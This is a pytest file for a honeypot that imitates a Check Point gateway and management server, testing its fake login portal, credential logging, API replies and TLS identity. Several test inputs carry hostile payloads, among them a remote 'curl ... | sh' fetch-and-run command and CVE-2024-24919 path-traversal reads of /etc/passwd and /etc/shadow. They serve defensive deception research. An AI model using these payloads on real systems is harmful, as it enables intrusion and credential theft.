"""The Check Point decoy: five ports of one management server and gateway.

The fleet presented no Check Point product, so the product's scanners were visible only as
port touches in the IDS and as portal paths on other decoys. These tests pin what the decoy
answers on each port and what it writes down.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import re
import socket
import ssl

import pytest
from cryptography import x509

import honeylens.honeypots.hp_checkpoint as cp
from honeylens.honeypots import checkpoint_pages as pages
from honeylens.honeypots.hp_checkpoint import CheckPointHoneypot

PEER = ("203.0.113.60", 51515)


class Reader:
    def __init__(self, *chunks: bytes):
        self._chunks = list(chunks)

    async def read(self, n: int = -1) -> bytes:
        if not self._chunks:
            return b""
        chunk = self._chunks.pop(0)
        if 0 <= n < len(chunk):
            self._chunks.insert(0, chunk[n:])
            chunk = chunk[:n]
        return chunk


class Writer:
    def __init__(self):
        self.sent = bytearray()

    def write(self, data: bytes) -> None:
        self.sent.extend(data)

    async def drain(self) -> None:
        pass

    def close(self) -> None:
        pass

    def get_extra_info(self, name, default=None):
        return default


@pytest.fixture
def decoy(tmp_path, monkeypatch):
    events: list[dict] = []

    def fake_log_event(protocol, peer, event, attack_type=None, severity=None, **kw):
        events.append(
            {
                **event,
                "_protocol": protocol,
                "_attack_type": attack_type,
                "_severity": severity,
                "_kw": kw,
            }
        )

    monkeypatch.setattr(cp, "log_event", fake_log_event)
    return CheckPointHoneypot(identity_dir=str(tmp_path / "identity")), events


def talk(hp, port: int, *chunks: bytes) -> bytes:
    writer = Writer()
    asyncio.run(hp.handle(port, Reader(*chunks), writer, PEER))
    return bytes(writer.sent)


def http(
    method: str, path: str, body: bytes = b"", content_type: str = "", extra: str = ""
) -> bytes:
    head = f"{method} {path} HTTP/1.1\r\nHost: 198.51.100.4\r\nUser-Agent: probe/1.0\r\n{extra}"
    if body:
        head += f"Content-Type: {content_type}\r\nContent-Length: {len(body)}\r\n"
    return head.encode() + b"\r\n" + body


def split(reply: bytes) -> tuple[str, dict[str, str], bytes]:
    head, _, body = reply.partition(b"\r\n\r\n")
    lines = head.decode().split("\r\n")
    return lines[0], dict(line.split(": ", 1) for line in lines[1:]), body


# ---- the portal -------------------------------------------------------------------------------

# The header set of a production gateway's portal, in its order (captured 2026-11-24).
PORTAL_HEADERS = [
    "Date", "Server", "Content-Type", "X-UA-Compatible", "Connection", "X-Frame-Options",
    "Strict-Transport-Security", "Content-Length",
]  # fmt: skip


def test_the_login_page_is_the_vendors_own_document_under_the_vendors_headers(decoy):
    hp, events = decoy

    status, headers, body = split(talk(hp, cp.PORTAL, http("GET", "/extender.html")))

    assert status == "HTTP/1.0 200 OK"
    assert list(headers) == PORTAL_HEADERS
    assert headers["Server"] == "Check Point SVN foundation"
    assert headers["Content-Type"] == "text/html" and headers["X-UA-Compatible"] == "IE=EmulateIE7"
    assert headers["Connection"] == "close" and headers["X-Frame-Options"] == "SAMEORIGIN"
    assert headers["Strict-Transport-Security"] == "max-age=31536000; includeSubDomains"
    assert headers["Content-Length"] == "9400" and len(body) == 9400
    assert hashlib.sha256(body).hexdigest() == pages.LOGIN_PAGE_SHA256
    assert b"<TITLE>SSL Network Extender Login</TITLE>" in body and b'action="/post"' in body
    ev = events[0]
    assert (
        ev["_protocol"] == "checkpoint" and ev["phase"] == "request" and ev["surface"] == "portal"
    )
    assert ev["path"] == "/extender.html" and ev["dst_port"] == 4434 and ev["status"] == 200
    # The central classifier names Check Point requests; a decoy verdict would switch it off.
    assert ev["_attack_type"] is None


def test_the_root_is_the_portal_page(decoy):
    hp, _ = decoy

    status, headers, body = split(talk(hp, cp.PORTAL, http("GET", "/")))

    assert status == "HTTP/1.0 200 OK" and list(headers) == PORTAL_HEADERS
    assert b"<TITLE>Check Point SSL Network Extender</TITLE>" in body and b"extender.html" in body
    assert b"theme/images/cp_logo.png" in body and b"theme/images/banner_background.png" in body
    # The login dialog is a pop-up window, as on the appliance; the plain link is the fallback.
    assert b'onclick="return openExtender();"' in body
    assert 'window.open("extender.html"' in pages.CODE_JS


def test_the_captured_document_holds_nothing_of_the_appliance_it_came_from():
    assert not re.search(r"\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}", pages.LOGIN_PAGE)
    assert "http://" not in pages.LOGIN_PAGE and "https://" not in pages.LOGIN_PAGE


@pytest.mark.parametrize(
    "path",
    [
        "/cookies.js",
        "/language/chkp/english/messages.js",
        "/theme/js/code.js",
        "/spacer.gif",
        "/bkg.gif",
        "/theme/images/small_logo.png",
        "/theme/images/cp_logo.png",
        "/theme/images/banner_background.png",
    ],
)
def test_everything_the_login_page_loads_is_there(decoy, path):
    hp, _ = decoy

    status, headers, body = split(talk(hp, cp.PORTAL, http("GET", path)))

    assert status == "HTTP/1.0 200 OK" and list(headers) == PORTAL_HEADERS and body


def _png_info(data: bytes) -> tuple[int, int]:
    """(width, height) of a PNG, after checking every chunk's checksum and inflating the image."""
    import struct
    import zlib

    assert data[:8] == b"\x89PNG\r\n\x1a\n"
    offset, size, kinds = 8, (0, 0), []
    while offset < len(data):
        (length,) = struct.unpack(">I", data[offset : offset + 4])
        kind, body = data[offset + 4 : offset + 8], data[offset + 8 : offset + 8 + length]
        (crc,) = struct.unpack(">I", data[offset + 8 + length : offset + 12 + length])
        assert crc == zlib.crc32(kind + body) & 0xFFFFFFFF, kind
        if kind == b"IHDR":
            size = struct.unpack(">II", body[:8])
        if kind == b"IDAT":
            assert len(zlib.decompress(body)) == size[1] * (1 + 4 * size[0])
        kinds.append(kind)
        offset += 12 + length
    assert kinds == [b"IHDR", b"IDAT", b"IEND"]
    return size


def test_the_images_are_valid_and_have_the_size_the_page_gives_them(decoy):
    """The first stand-in logo was typed in as hex with a bad checksum, and a browser drew a
    broken image where the logo belongs."""
    hp, _ = decoy

    _, headers, logo = split(talk(hp, cp.PORTAL, http("GET", "/theme/images/small_logo.png")))
    _, _, banner = split(talk(hp, cp.PORTAL, http("GET", "/theme/images/small_banner_bg.png")))

    assert headers["Content-Type"] == "image/png"
    assert _png_info(logo) == (30, 56)  # width and height in the page's <img> tag
    assert _png_info(banner)[1] >= 66


def test_a_deployment_can_supply_the_real_artwork_and_nothing_else(decoy, tmp_path):
    hp, _ = decoy
    assets = tmp_path / "identity" / "assets"
    assets.mkdir(parents=True)
    (assets / "small_logo.png").write_bytes(b"REAL-LOGO-BYTES")
    (assets / "secret.txt").write_bytes(b"not for clients")

    _, _, logo = split(talk(hp, cp.PORTAL, http("GET", "/theme/images/small_logo.png")))
    status, _, _ = split(talk(hp, cp.PORTAL, http("GET", "/theme/images/secret.txt")))
    escape, _, body = split(
        talk(hp, cp.PORTAL, http("GET", "/theme/images/../../checkpoint-ica.key"))
    )

    assert logo == b"REAL-LOGO-BYTES"
    assert status == "HTTP/1.0 404 Not Found"
    assert escape == "HTTP/1.0 404 Not Found" and b"PRIVATE KEY" not in body


def test_the_scripts_define_every_name_the_login_page_uses():
    used = set(re.findall(r"document\.write\((\w+)\)", pages.LOGIN_PAGE + pages.ROOT_PAGE))
    used |= {"ok_button", "cancel_button", "copyright", "CURRENT_DIRECTION"}
    used |= {"getCookie", "setCookie", "delCookie", "onButtOut"}
    defined = pages.COOKIES_JS + pages.MESSAGES_JS + pages.CODE_JS
    assert not {name for name in used if not re.search(rf"\b(?:var|function) {name}\b", defined)}


@pytest.mark.parametrize(
    ("path", "body", "page"),
    [
        (
            "/post",
            b"username=admin&password=Zima2026%21&reauthentication=0&timestamp=0&iSecureId=",
            "snx_login",
        ),
        ("/cgi-bin/home.tcl", b"userName=admin&userPass=Zima2026%21", "portal_login"),
        (
            "/sslvpn/Login/Login",
            b"selectedRealm=ssl_vpn&userName=admin&password=Zima2026%21",
            "portal_login",
        ),
    ],
)
def test_a_login_is_refused_and_what_was_typed_is_kept(decoy, path, body, page):
    hp, events = decoy

    reply = talk(hp, cp.PORTAL, http("POST", path, body, "application/x-www-form-urlencoded"))
    status, headers, document = split(reply)

    assert status == "HTTP/1.0 200 OK" and list(headers) == PORTAL_HEADERS
    assert b"SSL Network Extender Login" in document and f'action="{path}"'.encode() in document
    ev = events[0]
    assert (ev["username"], ev["password"], ev["password_len"]) == ("admin", "Zima2026!", 9)
    assert ev["page"] == page
    assert (ev["_attack_type"], ev["_severity"]) == ("CREDENTIAL", "MEDIUM")


def test_the_empty_form_the_portal_posts_on_load_is_not_a_login(decoy):
    hp, events = decoy
    body = b"username=&password=&reauthentication=0&timestamp=0&iSecureId="

    status, _, _ = split(
        talk(hp, cp.PORTAL, http("POST", "/post", body, "application/x-www-form-urlencoded"))
    )

    assert status == "HTTP/1.0 200 OK"
    assert events[0]["empty_form"] is True and events[0]["_attack_type"] is None


def test_a_securid_code_sent_apart_from_the_password_is_noted(decoy):
    hp, events = decoy
    body = b"username=jdoe&password=Pin1234&reauthentication=0&timestamp=0&iSecureId=482913"

    talk(hp, cp.PORTAL, http("POST", "/post", body, "application/x-www-form-urlencoded"))

    assert events[0]["securid_len"] == 6 and events[0]["username"] == "jdoe"


@pytest.mark.parametrize(
    ("path", "action"),
    [
        ("/sslvpn/Login/Login", "/sslvpn/Login/Login"),
        ("/Login/Login", "/Login/Login"),
        ("/cgi-bin/login.tcl", "/cgi-bin/home.tcl"),
    ],
)
def test_the_paths_this_products_scanners_ask_for_get_the_same_login_document(decoy, path, action):
    hp, events = decoy

    status, _, body = split(talk(hp, cp.PORTAL, http("GET", path)))

    assert status == "HTTP/1.0 200 OK" and f'action="{action}"'.encode() in body
    assert events[0]["page"] == "portal_login"


def test_the_management_api_refuses_a_login_in_its_own_words(decoy):
    hp, events = decoy
    body = json.dumps({"user": "api_admin", "password": "Vpn123!"}).encode()

    status, headers, reply = split(
        talk(hp, cp.PORTAL, http("POST", "/web_api/login", body, "application/json"))
    )

    assert status == "HTTP/1.0 400 Bad Request" and headers["Content-Type"] == "application/json"
    assert json.loads(reply)["code"] == "err_login_failed"
    ev = events[0]
    assert (
        ev["api_command"] == "login"
        and ev["username"] == "api_admin"
        and ev["password"] == "Vpn123!"
    )
    assert ev["_attack_type"] == "CREDENTIAL"


def test_a_management_command_without_a_session_is_refused_and_its_script_is_stored(decoy):
    hp, events = decoy
    script = {
        "script-name": "x",
        "script": "curl http://203.0.113.9/a | sh",
        "targets": ["gw-fw01"],
    }
    body = json.dumps(script).encode()
    request = http(
        "POST", "/web_api/v1.9/run-script", body, "application/json", "X-chkp-sid: forged\r\n"
    )

    status, _, reply = split(talk(hp, cp.PORTAL, request))

    assert status == "HTTP/1.0 401 Unauthorized"
    assert json.loads(reply)["code"] == "generic_err_wrong_session_id"
    ev = events[0]
    assert ev["api_command"] == "run-script"
    assert "curl http://203.0.113.9/a | sh" in ev["body_sample"]
    assert ev["headers"]["x-chkp-sid"] == "forged"
    assert ev["_attack_type"] is None
    assert ev["_kw"]["raw"].endswith(body)


def test_the_file_read_of_cve_2024_24919_gets_the_decoys_text_and_nothing_from_disk(decoy):
    # Until 2026-12-03 this was a 404. The answer is now a file, and the property that mattered
    # is kept: what comes back is the module's own constant, never a file of the host.
    hp, events = decoy
    request = http(
        "POST", "/clients/MyCRL", b"aCSHELL/../../../../../../../etc/passwd", "text/plain"
    )

    status, _, reply = split(talk(hp, cp.PORTAL, request))

    assert status == "HTTP/1.0 200 OK" and reply == cp._GAIA_PASSWD.encode()
    assert "aCSHELL/../" in events[0]["body_sample"]


def test_an_unknown_path_is_an_honest_404(decoy):
    hp, events = decoy

    status, headers, _ = split(talk(hp, cp.PORTAL, http("GET", "/no/such/thing")))

    assert status == "HTTP/1.0 404 Not Found" and list(headers) == PORTAL_HEADERS
    assert events[0]["status"] == 404


def test_an_authorization_header_is_recorded_by_its_shape(decoy):
    hp, events = decoy

    talk(
        hp,
        cp.PORTAL,
        http("GET", "/web_api/show-session", extra="Authorization: Basic " + "A" * 65 + "\r\n"),
    )

    carriers = events[0]["b64_carriers"]
    assert carriers[0]["carrier"] == "basic" and "A" * 65 not in json.dumps(carriers)


# ---- CPM, the Internal CA, the raw ports ------------------------------------------------------


def test_the_cpm_service_records_whatever_it_is_asked(decoy):
    hp, events = decoy
    body = b"<soap:Envelope><m:run/></soap:Envelope>"

    status, _, _ = split(
        talk(hp, cp.CPM, http("POST", "/cpmws/UpgradeSvcRemote", body, "text/xml"))
    )

    assert status == "HTTP/1.0 404 Not Found"
    ev = events[0]
    assert (
        ev["surface"] == "cpm"
        and ev["dst_port"] == 19009
        and ev["cpm_service"] == "UpgradeSvcRemote"
    )
    assert "soap:Envelope" in ev["body_sample"]


def test_the_internal_ca_serves_a_crl_that_names_the_management_server(decoy):
    hp, events = decoy

    status, headers, body = split(talk(hp, cp.ICA, http("GET", "/ICA_CRL1.crl")))

    assert status == "HTTP/1.0 200 OK" and headers["Content-Type"] == "application/pkix-crl"
    assert headers["Server"] == "Check Point SVN foundation"
    assert "Strict-Transport-Security" not in headers  # a plain HTTP port
    issuer = x509.load_der_x509_crl(body).issuer.rfc4514_string()
    assert issuer == f"O={hp.identity.ica_name}" and hp.identity.ica_name.startswith("mgmt-sms01..")
    assert events[0]["surface"] == "ica" and events[0]["ica_crl_served"] is True


def test_the_topology_service_tells_the_gateways_name_in_two_steps(decoy):
    hp, events = decoy

    sent = talk(hp, cp.TOPOLOGY, cp.TOPOLOGY_HELLO, b"\x00\x00\x00\x0bsecuremote\x00")

    assert sent.startswith(b"Y\x00\x00\x00")
    name = sent[4:]
    assert int.from_bytes(name[:4], "big") == len(name) - 4
    assert name[4:].startswith(b"CN=gw-fw01,O=mgmt-sms01..") and name.endswith(b"\x00")
    ev = events[0]
    assert ev["phase"] == "topology_request" and ev["stage"] == 2 and ev["name_disclosed"] is True
    assert ev["dst_port"] == 264 and (ev["_attack_type"], ev["_severity"]) == ("VPN_RECON", "LOW")


def test_a_hello_with_no_question_is_acknowledged_and_recorded(decoy):
    hp, events = decoy

    assert talk(hp, cp.TOPOLOGY, cp.TOPOLOGY_HELLO) == b"Y\x00\x00\x00"
    assert events[0]["stage"] == 1 and events[0]["name_disclosed"] is False


def test_something_else_on_the_topology_port_gets_silence_and_a_row(decoy):
    hp, events = decoy

    assert talk(hp, cp.TOPOLOGY, b"GET / HTTP/1.0\r\n\r\n") == b""
    assert events[0]["phase"] == "foreign_protocol" and events[0]["foreign_guess"] == "http"
    assert events[0]["_attack_type"] == "SCANNER"


def test_cpmi_reads_and_stays_silent(decoy):
    hp, events = decoy
    hello = bytes.fromhex("0000002c0000000100000000") + bytes(range(200, 232))

    assert talk(hp, cp.CPMI, hello) == b""
    ev = events[0]
    assert ev["phase"] == "cpmi_connect" and ev["dst_port"] == 18190
    assert ev["first_bytes_hex"] == hello[:64].hex() and ev["_attack_type"] == "VPN_RECON"


@pytest.mark.parametrize("port", [cp.PORTAL, cp.CPMI, cp.TOPOLOGY])
def test_a_connection_that_says_nothing_leaves_one_row(decoy, port):
    hp, events = decoy

    assert talk(hp, port) == b""
    assert [e["phase"] for e in events] == ["connect_only"]


# ---- identity, listeners, TLS -----------------------------------------------------------------


def test_the_identity_survives_a_restart_and_differs_between_deployments(tmp_path):
    first = CheckPointHoneypot(identity_dir=str(tmp_path / "a")).identity
    again = CheckPointHoneypot(identity_dir=str(tmp_path / "a")).identity
    other = CheckPointHoneypot(identity_dir=str(tmp_path / "b")).identity

    assert first.ica_name == again.ica_name != other.ica_name
    assert (
        first.cert_path.read_bytes() == again.cert_path.read_bytes() != other.cert_path.read_bytes()
    )
    assert oct(first.key_path.stat().st_mode & 0o777) == "0o600"


def test_the_decoy_listens_on_its_five_ports(monkeypatch):
    monkeypatch.delenv("HP_CHECKPOINT_PORT", raising=False)
    expected = [(4434, 4434), (19009, 19009), (18190, 18190), (18264, 18264), (30264, 264)]

    assert CheckPointHoneypot().listen_ports() == expected
    # What the manifest puts in the container's environment must not read as a custom port.
    monkeypatch.setenv("HP_CHECKPOINT_PORT", "30264")
    assert CheckPointHoneypot().listen_ports() == expected
    monkeypatch.setenv("HP_CHECKPOINT_PORT", "8434")
    assert CheckPointHoneypot().listen_ports() == [(8434, 0)]


def test_the_portal_speaks_tls_with_a_certificate_issued_by_the_internal_ca(decoy):
    hp, events = decoy
    hp.load_tls()

    def client(port: int):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with socket.create_connection(("127.0.0.1", port), 5) as raw, ctx.wrap_socket(raw) as tls:
            tls.sendall(http("GET", "/extender.html"))
            data = b""
            while chunk := tls.recv(4096):
                data += chunk
            return data, x509.load_der_x509_certificate(tls.getpeercert(binary_form=True))

    async def scenario():
        try:
            servers = await hp.serve("127.0.0.1", [(0, cp.PORTAL)])
        except OSError as exc:
            pytest.skip(f"cannot listen on loopback: {exc}")
        try:
            result = await asyncio.to_thread(client, servers[0].sockets[0].getsockname()[1])
            await asyncio.sleep(0.2)
            return result
        finally:
            for s in servers:
                s.close()

    reply, cert = asyncio.run(scenario())

    assert reply.startswith(b"HTTP/1.0 200 OK") and b"SSL Network Extender Login" in reply
    assert cert.issuer.rfc4514_string() == f"O={hp.identity.ica_name}"
    assert "CN=gw-fw01 VPN Certificate" in cert.subject.rfc4514_string()
    assert events[0]["tls"] is True and events[0]["dst_port"] == 4434


# ---- CVE-2024-24919 ---------------------------------------------------------------------------
#
# Six requests in two passes (11-30 and 12-03) asked the portal and the CRL port for the
# password file, and the decoy said 404 to all of them.

MYCRL = b"aCSHELL/../../../../../../../etc/"


def test_the_file_read_returns_a_password_file(decoy):
    hp, events = decoy

    status, headers, body = split(talk(hp, cp.PORTAL, http("POST", "/clients/MyCRL", MYCRL + b"passwd", "text/plain")))  # fmt: skip

    assert status == "HTTP/1.0 200 OK"
    assert headers["Server"] == "Check Point SVN foundation"
    assert b"admin:x:0:0:" in body and b"/etc/cli.sh" in body
    assert events[-1]["exploit"] == "CVE-2024-24919"
    assert events[-1]["file_requested"] == "/etc/passwd"
    assert events[-1]["file_served"] is True
    assert events[-1]["status"] == 200


def test_the_shadow_file_is_stable_and_is_the_hash_of_nothing(decoy):
    hp, _ = decoy
    request = http("POST", "/clients/MyCRL", MYCRL + b"shadow", "text/plain")

    first = split(talk(hp, cp.PORTAL, request))[2]
    second = split(talk(hp, cp.PORTAL, request))[2]

    assert first == second  # a gateway does not change its password file between two reads
    admin = next(line for line in first.decode().splitlines() if line.startswith("admin:"))
    assert re.fullmatch(r"admin:\$6\$[./0-9A-Za-z]{16}\$[./0-9A-Za-z]{86}:\d+:0:99999:8:::", admin)
    assert b"nobody:*:" in first


def test_two_deployments_do_not_share_a_shadow_file():
    assert cp.gaia_file("mgmt..aaaaaa", "/etc/shadow") != cp.gaia_file("mgmt..bbbbbb", "/etc/shadow")  # fmt: skip


@pytest.mark.parametrize(
    "body",
    [
        b"../../../../../../../etc/passwd",  # no allowed name: the gateway refuses it
        b"aCSHELL/etc/passwd",  # never leaves the download directory
        b"aCSHELL/../../etc/passwd",  # not enough dots to reach the root
        b"aCSHELL/../../../../../../../etc/hostname-that-is-not-here",
        b"",
    ],
)
def test_what_the_gateway_would_not_serve_is_still_404(decoy, body):
    hp, events = decoy

    status, _, _ = split(talk(hp, cp.PORTAL, http("POST", "/clients/MyCRL", body, "text/plain")))

    assert status == "HTTP/1.0 404 Not Found"
    assert events[-1]["file_served"] is False


def test_the_crl_port_does_not_have_the_portals_endpoint(decoy):
    hp, _ = decoy

    status, _, _ = split(talk(hp, cp.ICA, http("POST", "/clients/MyCRL", MYCRL + b"passwd", "text/plain")))  # fmt: skip

    assert status == "HTTP/1.0 404 Not Found"
